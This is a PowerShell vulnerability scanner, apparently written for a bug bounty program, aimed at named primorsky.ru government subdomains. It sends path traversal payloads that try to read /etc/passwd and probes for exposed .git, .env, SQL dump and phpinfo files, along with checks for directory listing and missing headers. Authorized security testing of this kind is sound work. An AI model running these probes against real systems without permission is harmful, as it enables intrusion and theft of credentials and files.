chcp 65001 | Out-Null
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8

# Баг-баунти хедер (НЕ светить в скринах/отчётах!)
$BugBountyHeader = "X-BugBounty"
$BugBountyToken  = "не не не это мое!"  # твой токен из ЛК

$Headers = @{
    $BugBountyHeader = $BugBountyToken
    "User-Agent"     = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/158"
    "Accept"         = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
}

# Только домены из скоупа программы
$targets = @(
    "https://primorsky.ru",
    "https://gradpotential.primorsky.ru",
    "https://gosuslugi.primorsky.ru",
    "https://appeals.primorsky.ru",
    "https://garnet.primorsky.ru",
    "https://geoportal.primorsky.ru",
    "https://isogd.primorsky.ru"
)

$DelayMs = 100  # 10 rps = лимит программы

function Get-Page([string]$Url) {
    Start-Sleep -Milliseconds $DelayMs
    try {
        $r = Invoke-WebRequest -Uri $Url -Headers $Headers -UseBasicParsing -TimeoutSec 5
        [pscustomobject]@{ Status=[int]$r.StatusCode; Server=$r.Headers["Server"]; Length=$r.Content.Length; Content=$r.Content }
    } catch {
        $c = $_.Exception.Response.StatusCode.value__
        [pscustomobject]@{ Status=$c; Server=''; Length=0; Content='' }
    }
}

# === CHECK 1: Server Version Disclosure ===
Write-Host "`n=== CHECK 1: Server Version Disclosure ===" -ForegroundColor Cyan
foreach ($t in $targets) {
    $r = Get-Page $t
    if ($r.Server) {
        Write-Host ("  [{0}] Server: {1}" -f $t, $r.Server) -ForegroundColor Yellow
    } else {
        Write-Host ("  [{0}] Server header hidden" -f $t) -ForegroundColor Green
    }
}

# === CHECK 2: Directory Listing (autoindex) ===
Write-Host "`n=== CHECK 2: Directory Listing ===" -ForegroundColor Cyan
$dirs = @("/uploads/", "/files/", "/static/", "/downloads/", "/docs/", "/backup/", "/tmp/", "/media/", "/assets/", "/images/")
foreach ($t in $targets) {
    foreach ($d in $dirs) {
        $r = Get-Page "$t$d"
        # Исправлено: регулярка в одинарных кавычках, без экранирования
        if ($r.Status -eq 200 -and $r.Content -match 'Index of|<title>Directory|href="\.\./"') {
            Write-Host ("  [VULN] {0}{1} -> Directory listing enabled" -f $t, $d) -ForegroundColor Red
        }
    }
}

# === CHECK 3: Path Traversal ===
Write-Host "`n=== CHECK 3: Path Traversal ===" -ForegroundColor Cyan
$traversalPaths = @(
    "/static/..%2f..%2f..%2fetc%2fpasswd",
    "/files/..%2f..%2f..%2fetc%2fpasswd",
    "/uploads/..%2f..%2f..%2fetc%2fpasswd",
    "/download?file=..%2f..%2f..%2fetc%2fpasswd",
    "/file?name=..%2f..%2f..%2fetc%2fpasswd",
    "/attachment?path=..%2f..%2f..%2fetc%2fpasswd"
)
foreach ($t in $targets) {
    foreach ($p in $traversalPaths) {
        $r = Get-Page "$t$p"
        if ($r.Status -eq 200 -and $r.Content -match 'root:.*:.*:|uid=0|/bin/bash') {
            Write-Host ("  [VULN] {0}{1} -> Path traversal successful!" -f $t, $p) -ForegroundColor Red
        }
    }
}

# === CHECK 4: Hidden Files ===
Write-Host "`n=== CHECK 4: Hidden Files Exposure ===" -ForegroundColor Cyan
$hiddenFiles = @("/.git/HEAD", "/.git/config", "/.env", "/web.config", "/backup.sql", "/dump.sql", "/phpinfo.php", "/info.php", "/nginx_status", "/server-status", "/robots.txt", "/sitemap.xml")
foreach ($t in $targets) {
    foreach ($f in $hiddenFiles) {
        $r = Get-Page "$t$f"
        if ($r.Status -eq 200 -and $r.Length -gt 10) {
            Write-Host ("  [VULN] {0}{1} -> 200 (len={2})" -f $t, $f, $r.Length) -ForegroundColor Red
        }
    }
}

# === CHECK 5: Security Headers ===
Write-Host "`n=== CHECK 5: Security Headers ===" -ForegroundColor Cyan
foreach ($t in $targets) {
    try {
        $r = Invoke-WebRequest -Uri $t -Headers $Headers -UseBasicParsing -TimeoutSec 5 -Method Head
        $h = $r.Headers
        $missing = @()
        if (-not $h["X-Frame-Options"]) { $missing += "X-Frame-Options" }
        if (-not $h["Content-Security-Policy"]) { $missing += "CSP" }
        if (-not $h["X-Content-Type-Options"]) { $missing += "X-Content-Type-Options" }
        if (-not $h["Strict-Transport-Security"]) { $missing += "HSTS" }
        
        if ($missing.Count -gt 0) {
            Write-Host ("  [WARN] {0} missing: {1}" -f $t, ($missing -join ", ")) -ForegroundColor Yellow
        } else {
            Write-Host ("  [OK] {0} all security headers present" -f $t) -ForegroundColor Green
        }
    } catch { }
}

Write-Host "`n=== DONE ===" -ForegroundColor Cyan
Write-Host "Screenshots of this output = your lab report." -ForegroundColor DarkGray